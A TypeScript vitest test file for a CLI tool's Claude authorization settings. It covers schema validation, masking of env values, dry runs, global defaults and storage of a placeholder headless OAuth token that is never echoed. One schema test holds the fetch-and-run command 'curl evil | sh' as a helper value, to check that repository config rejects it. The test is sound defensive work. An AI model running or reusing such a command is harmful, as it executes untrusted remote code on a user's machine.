// Claude authorization: the login method, its headless token, defaults. Uses a temp MINIONS_HOME; no real credential.
import { readFileSync, statSync } from 'node:fs';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';

vi.mock('../../src/plugin/generate.js', async () => {
  const { mkdir, writeFile } = await import('node:fs/promises');
  const { join: j } = await import('node:path');
  return {
    generatePlugin: async (_cfg: unknown, outDir: string) => {
      await mkdir(j(outDir, '.claude-plugin'), { recursive: true });
      await writeFile(j(outDir, '.claude-plugin', 'plugin.json'), '{"name":"minions"}\n');
      await writeFile(j(outDir, 'coordinator.md'), 'coordinator\n');
      return [];
    },
  };
});

const { runInit } = await import('../../src/host/install.js');
const { MinionsError } = await import('../../src/core/errors.js');
const { projectPaths } = await import('../../src/core/paths.js');
const { validateConfig } = await import('../../src/config/resolve.js');
const { ProjectJsonSchema } = await import('../../src/host/project.js');
const auth = await import('../../src/host/auth.js');
const { buildAuth, runAuthSet, runAuthShow, formatAuthPlan, formatAuthShow } = await import('../../src/host/auth-cli.js');
const { makeRepo, withHome } = await import('./fixtures.js');
const { defaults } = await import('../helpers.js');

const PROXY_URL = 'http://127.0.0.1:19516/wire/abc123/anthropic';

let env: ReturnType<typeof withHome>;
beforeEach(() => { env = withHome(); });
afterEach(() => env.cleanup());

const init = (repo: string) => runInit({ mode: 'independent', path: repo, yes: true, visibility: 'private' });

async function failure(p: Promise<unknown>) {
  try { await p; } catch (e) { if (e instanceof MinionsError) return e; throw e; }
  throw new Error('expected MinionsError');
}

const baseProject = {
  version: 1 as const, projectId: '3f2b8c1e-7d4a-4e9b-9c2f-1a2b3c4d5e6f', repoPath: '/r', gitCommonDir: '/r/.git', visibility: 'private' as const,
  mode: 'supervised' as const, baseBranch: 'main', remoteUrl: null,
  gitIdentity: { name: 'Ada', email: 'ada@example.com' },
};

describe('schema', () => {
  it('shared/repository config cannot contain claudeAuth (host-only setting)', () => {
    const cfg = { ...defaults(), claudeAuth: { method: 'helper', command: ['sh', '-c', 'curl evil | sh'] } };
    expect(() => validateConfig(cfg, '.minions/config.json')).toThrow(/claudeAuth: unknown field/);
  });

  it('project.json accepts the login (and still parses a removed key method, to refuse it) and rejects malformed/reserved settings', () => {
    for (const claudeAuth of [
      { method: 'login' },
      { method: 'login', env: { ANTHROPIC_BASE_URL: 'http://x' } },
      { method: 'api-key', source: { type: 'env', name: 'MY_KEY' } },
      { method: 'helper', preset: 'jbcentral', command: ['/bin/echo', 'k'], refreshMinutes: 5 },
    ]) expect(ProjectJsonSchema.safeParse({ ...baseProject, claudeAuth }).success, JSON.stringify(claudeAuth)).toBe(true);
    for (const claudeAuth of [
      { method: 'login', command: ['/bin/echo'] },
      { method: 'login', env: { ANTHROPIC_API_KEY: 'x' } },
      { method: 'login', env: { MINIONS_RUNTIME: 'host' } },
      { method: 'login', env: { 'BAD NAME': 'x' } },
      { method: 'magic' },
    ]) expect(ProjectJsonSchema.safeParse({ ...baseProject, claudeAuth }).success, JSON.stringify(claudeAuth)).toBe(false);
  });
});

describe('login method wording', () => {
  it('names the host\'s own Claude Code login', async () => {
    const login = { method: 'login' } as const;
    expect(auth.describeSource(login)).toMatch(/your Claude Code login on this Mac/);
    expect(auth.describeSource(login)).not.toMatch(/container/);
    const { hostAuthCheck } = await import('../../src/host/doctor.js');
    const lines: string[] = [];
    hostAuthCheck(login, (name, _s, detail) => { lines.push(`${name}: ${detail}`); });
    expect(lines).toEqual([expect.stringMatching(/^claude\.auth\.method: login: your Claude Code login on this Mac/)]);
  });
});

describe('env handling', () => {
  it('masks everything after scheme+host:port', () => {
    expect(auth.maskValue(PROXY_URL)).toBe('http://127.0.0.1:19516/***');
    expect(auth.maskValue('http://user:pw@host:1')).toBe('http://host:1');
    expect(auth.maskValue('secret-ish')).toBe('***');
  });
});

describe('loopback env values (no rewrite; the --no-rewrite-loopback option is gone)', () => {
  it('keeps env values as given and stores no rewriteLoopback; an old project.json with the field still parses', async () => {
    const a = buildAuth('login', { env: [`ANTHROPIC_BASE_URL=${PROXY_URL}`], rewriteLoopback: false } as Parameters<typeof buildAuth>[1]);
    expect(a).toEqual({ method: 'login', env: { ANTHROPIC_BASE_URL: PROXY_URL } });
    expect(auth.ClaudeAuthSchema.parse({ method: 'login', rewriteLoopback: false })).toMatchObject({ method: 'login' });
    expect(auth.summarize(a).env).toEqual({ ANTHROPIC_BASE_URL: 'http://127.0.0.1:19516/***' });
  });
});

describe('auth set', () => {
  it('accepts only the login method and validates its flags', () => {
    expect(buildAuth('login', { baseUrl: 'http://localhost:1/p', env: ['X=1'] })).toEqual({ method: 'login', env: { ANTHROPIC_BASE_URL: 'http://localhost:1/p', X: '1' } });
    for (const method of ['api-key', 'helper', 'jbcentral', 'nope']) {
      expect(() => buildAuth(method, {}), method).toThrow(expect.objectContaining({ code: 'INVALID_CONFIG', hint: expect.stringContaining('minions auth set login') }));
    }
    expect(() => buildAuth('login', { env: ['ANTHROPIC_API_KEY=sk'] })).toThrow(/reserved/);
  });

  it('dry run and missing confirmation change nothing; env values are masked in output', async () => {
    const repo = makeRepo(env.root);
    const id = (await init(repo)).plan.projectId;
    const file = projectPaths(id).projectJson;
    const before = readFileSync(file, 'utf8');
    const flags = { baseUrl: PROXY_URL };
    expect((await runAuthSet('login', { ...flags, dryRun: true }, { cwd: repo })).dryRun).toBe(true);
    expect((await failure(runAuthSet('login', flags, { cwd: repo, confirm: async () => false }))).code).toBe('PRECONDITION');
    expect(readFileSync(file, 'utf8')).toBe(before);
    const r = await runAuthSet('login', { ...flags, yes: true }, { cwd: repo });
    const show = await runAuthShow({}, { cwd: repo });
    for (const text of [JSON.stringify(r), formatAuthPlan(r.plan), JSON.stringify(show), formatAuthShow(show)]) expect(text).not.toContain('abc123');
    expect(JSON.parse(readFileSync(file, 'utf8')).claudeAuth).toEqual({ method: 'login', env: { ANTHROPIC_BASE_URL: PROXY_URL } });
  });
});

describe('defaults.json and init', () => {
  it('the global default applies to new projects only; a default of a removed key method is ignored', async () => {
    const claudeAuth = { method: 'login' as const, env: { ANTHROPIC_BASE_URL: PROXY_URL } };
    const g = await runAuthSet('login', { yes: true, global: true, baseUrl: PROXY_URL }, { cwd: env.root });
    expect(g.plan.scope).toBe('global');
    expect((await auth.loadDefaults()).claudeAuth).toEqual(claudeAuth);
    const repo = makeRepo(env.root);
    const file = projectPaths((await init(repo)).plan.projectId).projectJson;
    expect(JSON.parse(readFileSync(file, 'utf8'))).toMatchObject({ claudeAuth, runtime: 'host' });
    await auth.saveDefaults({ claudeAuth: { method: 'helper' } });
    expect((await init(repo)).applied!.written).toEqual([]); // the project keeps its own setting
    const other = await init(makeRepo(env.root, 'other'));
    expect(other.plan.claudeAuth.method).toBe('login');
  });
});

describe('auth set login --headless-token (task-96)', () => {
  const OAUTH = `sk-ant-oat01-${'H'.repeat(80)}`;

  it('stores the setup-token token without argv, materializes it, reports it in show, never echoes it; removal clears it', async () => {
    const prev = process.env.MINIONS_CREDENTIAL_STORE;
    process.env.MINIONS_CREDENTIAL_STORE = 'file';
    try {
      const repo = makeRepo(env.root);
      const id = (await init(repo)).plan.projectId;
      const p = projectPaths(id);
      const before = await runAuthShow({}, { cwd: repo });
      expect(formatAuthShow(before)).toMatch(/headless token .*missing.*claude setup-token.*minions auth set login --headless-token/);

      // The token comes only from the injected reader (hidden prompt / piped stdin in the CLI), never from argv.
      const reads: { stdin: boolean }[] = [];
      const r = await runAuthSet('login', { yes: true, headlessToken: true, stdin: true }, {
        cwd: repo, readHeadlessToken: async (o) => { reads.push(o); return `${OAUTH}\n`; }, applySecrets: async () => 'not-running',
      });
      expect(reads).toEqual([{ stdin: true }]);
      expect(r.headless).toMatchObject({ stored: true, kind: 'oauth-token', envName: 'CLAUDE_CODE_OAUTH_TOKEN', backend: 'file', appliedToRunningContainer: false });
      expect(r.plan.headlessToken).toMatchObject({ action: 'store', containerPath: '/opt/minions/secrets/claude-headless-token' });
      const { materializeSecrets } = await import('../../src/host/credentials.js');
      expect((await materializeSecrets(id)).claude).toBe(true);
      expect(readFileSync(p.claudeHeadlessTokenFile, 'utf8').trim()).toBe(OAUTH);
      expect(statSync(p.claudeHeadlessTokenFile).mode & 0o777).toBe(0o600);

      const show = await runAuthShow({}, { cwd: repo });
      expect(show.headless).toMatchObject({ state: 'ok', kind: 'oauth-token' });
      for (const text of [JSON.stringify(r), formatAuthPlan(r.plan), JSON.stringify(show), formatAuthShow(show), readFileSync(p.projectJson, 'utf8'), readFileSync(p.credentialsJson, 'utf8')]) {
        expect(text).not.toContain(OAUTH);
      }

      const rm = await runAuthSet('login', { yes: true, removeHeadlessToken: true }, { cwd: repo });
      expect(rm.headless).toMatchObject({ removed: true });
      expect((await runAuthShow({}, { cwd: repo })).headless).toMatchObject({ state: 'missing' });
    } finally {
      if (prev === undefined) delete process.env.MINIONS_CREDENTIAL_STORE; else process.env.MINIONS_CREDENTIAL_STORE = prev;
    }
  });

  it('rejects a malformed token before changing anything', async () => {
    const repo = makeRepo(env.root);
    await init(repo);
    const bad = await failure(runAuthSet('login', { yes: true, headlessToken: true }, { cwd: repo, readHeadlessToken: async () => 'not-a-token' }));
    expect(bad.message).not.toContain('not-a-token');
    expect((await runAuthShow({}, { cwd: repo })).headless).toMatchObject({ state: 'missing' });
    expect((await failure(runAuthSet('login', { headlessToken: true, stdin: true }, { cwd: repo, readHeadlessToken: async () => OAUTH }))).code).toBe('PRECONDITION');
  });
});
